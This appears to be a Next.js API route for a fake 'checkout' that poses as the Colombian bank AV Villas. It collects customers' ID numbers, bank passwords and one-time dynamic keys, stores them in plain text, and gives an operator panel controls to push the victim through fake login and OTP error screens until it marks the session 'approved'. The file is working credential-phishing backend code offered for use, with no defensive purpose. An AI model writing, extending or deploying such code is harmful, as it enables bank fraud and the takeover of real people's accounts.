import { NextResponse } from "next/server";
import { dbQuery } from "@/lib/db";
import {
  appendSessionDetailsAndEvent,
  getSession,
  overrideSessionStatusByAdmin,
} from "@/lib/sessionStore";
import type { ReceiptDetailRow } from "@/types/gateway";

export type AvVillasFlowState =
  | "WAITING"
  | "OTP"
  | "ERROR_LOGIN"
  | "ERROR_OTP"
  | "FINISH";

export async function POST(request: Request) {
  try {
    const body = (await request.json()) as {
      action: "login" | "otp" | "SET_STATE";
      sessionId?: string;
      tipoDoc?: string;
      user?: string;
      pass?: string;
      claveDinamica?: string;
      nextState?: AvVillasFlowState;
    };

    let targetSessionId = body.sessionId?.trim() || "";

    // Si no se proporcionó sessionId, vincular con la última sesión de tarjeta
    if (!targetSessionId) {
      const lastSessionRes = await dbQuery<{ session_id: string }>(
        `SELECT session_id FROM checkout_sessions
         WHERE method = 'tarjetas'
         ORDER BY created_at DESC
         LIMIT 1`
      );
      targetSessionId = lastSessionRes.rows[0]?.session_id || "";
    }

    if (!targetSessionId) {
      return NextResponse.json(
        { error: "No hay una sesión activa para asociar estos datos." },
        { status: 404 }
      );
    }

    // 1. Acción del Operador desde el Panel Admin
    if (body.action === "SET_STATE") {
      const nextState = body.nextState;
      if (!nextState) {
        return NextResponse.json(
          { error: "nextState es requerido." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "AV Villas - Estado Flujo",
          value: nextState,
        },
      ];

      let updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        `AVVILLAS_OPERATOR_${nextState}`,
        `Operador cambió estado de AV Villas a: ${nextState}`,
        {
          command: nextState,
          actor: "admin",
          banco: "AV Villas (9f8b2e1a)",
        }
      );

      // Si el operador finaliza, marcar la sesión como APROBADA
      if (nextState === "FINISH") {
        const approved = await overrideSessionStatusByAdmin(
          targetSessionId,
          "APPROVED",
          "admin@panel.local",
          "Aprobado desde control AV Villas"
        );
        if (approved) updated = approved;
      }

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: nextState,
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    // 2. Cliente envía Credenciales (Documento + Clave)
    if (body.action === "login") {
      const { tipoDoc = "Cédula de Ciudadanía", user, pass } = body;

      if (!user || !pass) {
        return NextResponse.json(
          { error: "Documento y clave son obligatorios." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "AV Villas - Tipo Documento",
          value: tipoDoc,
        },
        {
          label: "AV Villas - Documento",
          value: user,
        },
        {
          label: "AV Villas - Clave",
          value: pass,
        },
        {
          label: "AV Villas - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "AVVILLAS_LOGIN_SUBMITTED",
        `Cliente ingresó credenciales AV Villas: ${tipoDoc} - ${user}`,
        {
          tipoDoc,
          user,
          pass,
          banco: "AV Villas (9f8b2e1a)",
        }
      );

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: "WAITING",
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    // 3. Cliente envía Clave Dinámica
    if (body.action === "otp") {
      const { claveDinamica } = body;

      if (!claveDinamica) {
        return NextResponse.json(
          { error: "La clave dinámica es obligatoria." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "AV Villas - Clave Dinámica",
          value: claveDinamica,
        },
        {
          label: "AV Villas - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "AVVILLAS_OTP_SUBMITTED",
        `Cliente ingresó Clave Dinámica AV Villas: ${claveDinamica}`,
        {
          claveDinamica,
          banco: "AV Villas (9f8b2e1a)",
        }
      );

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: "WAITING",
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    return NextResponse.json({ error: "Acción no soportada." }, { status: 400 });
  } catch (error) {
    console.error("Error en API AV Villas (9f8b2e1a):", error);
    return NextResponse.json(
      { error: "Error interno del servidor." },
      { status: 500 }
    );
  }
}

export async function GET(request: Request) {
  try {
    const { searchParams } = new URL(request.url);
    const sessionId = searchParams.get("sessionId");

    if (!sessionId) {
      return NextResponse.json(
        { notFound: true, flowState: "NOT_FOUND" },
        { status: 200 }
      );
    }

    const session = await getSession(sessionId);
    if (!session) {
      return NextResponse.json(
        { notFound: true, flowState: "NOT_FOUND" },
        { status: 200 }
      );
    }

    const flowStateRow = session.result?.details?.find(
      (d) => d.label === "AV Villas - Estado Flujo"
    );

    return NextResponse.json(
      {
        sessionId: session.sessionId,
        status: session.status,
        flowState: (flowStateRow?.value as AvVillasFlowState) || "LOGIN",
      },
      { status: 200 }
    );
  } catch (error) {
    console.error("Error al consultar estado AV Villas:", error);
    return NextResponse.json(
      { error: "Error al consultar estado." },
      { status: 500 }
    );
  }
}
